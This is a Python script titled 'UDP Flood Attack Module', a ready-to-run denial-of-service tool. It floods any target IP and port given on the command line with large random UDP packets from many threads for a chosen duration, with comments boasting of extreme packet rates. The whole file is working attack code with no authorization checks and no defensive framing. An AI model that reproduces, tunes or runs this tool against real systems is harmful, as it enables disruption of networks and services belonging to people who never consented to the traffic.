#!/usr/bin/env python3
"""
UDP Flood Attack Module
"""
import socket
import threading
import time
import random
import argparse
import sys

class UDPFloodAttack:
    # Pre-generated packets for maximum speed
    MAX_PACKET = 65507

    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = int(port)
        self.threads = int(threads)
        self.duration = self.parse_duration(duration)
        self.running = True
        self.packets_sent = 0
        # Pre-generate large buffers
        self._buffers = [
            bytes(random.getrandbits(8) for _ in range(1400)),
            bytes(random.getrandbits(8) for _ in range(8192)),
            bytes(random.getrandbits(8) for _ in range(32768)),
            bytes(random.getrandbits(8) for _ in range(self.MAX_PACKET)),
        ]

    def parse_duration(self, duration_str):
        """Parses duration in seconds"""
        if duration_str.endswith('s'):
            return int(duration_str[:-1])
        elif duration_str.endswith('m'):
            return int(duration_str[:-1]) * 60
        elif duration_str.endswith('h'):
            return int(duration_str[:-1]) * 3600
        else:
            return int(duration_str)
    
    def attack_thread(self):
        """UDP Attack Thread - Extremely Aggressive"""
        end_time = time.time() + self.duration
        addr = (self.target, self.port)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1048576)
        except Exception:
            pass
        bufs = self._buffers

        while self.running and time.time() < end_time:
            try:
                for _ in range(20000): # Extreme batch size for 2M+ packets
                    sock.sendto(bufs[random.randint(0, 3)], addr)
                    self.packets_sent += 1
            except Exception:
                pass
        try:
            sock.close()
        except Exception:
            pass
    
    def start(self):
        """Launches the attack"""
        print(f"[*] Launching UDP Flood on {self.target}:{self.port}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Duration: {self.duration}s")
        print("[*] Attack in progress...")
        
        threads = []
        for i in range(self.threads):
            t = threading.Thread(target=self.attack_thread)
            t.daemon = True
            t.start()
            threads.append(t)
        
        start_time = time.time()
        try:
            while self.running and time.time() < start_time + self.duration:
                time.sleep(1)
                elapsed = time.time() - start_time
                rate = self.packets_sent / elapsed if elapsed > 0 else 0
                remaining = self.duration - elapsed
                sys.stdout.write(f"\r\033[96m[*]\033[0m Attack Running | \033[93mPackets: {self.packets_sent}\033[0m | \033[92mRate: {rate:.2f} p/s\033[0m | \033[91mTime: {remaining:.0f}s\033[0m   ")
                sys.stdout.flush()
        except KeyboardInterrupt:
            pass
            
        self.running = False
        
        for t in threads:
            t.join(timeout=1)
        
        print(f"\n[*] Attack finished!")
        print(f"[*] Total packets sent: {self.packets_sent}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='UDP Flood Attack')
    parser.add_argument('--target', required=True, help='Target IP')
    parser.add_argument('--port', required=True, help='Port')
    parser.add_argument('--threads', required=True, help='Number of threads')
    parser.add_argument('--duration', required=True, help='Duration (e.g., 60s)')
    
    args = parser.parse_args()
    
    attack = UDPFloodAttack(args.target, args.port, args.threads, args.duration)
    attack.start()
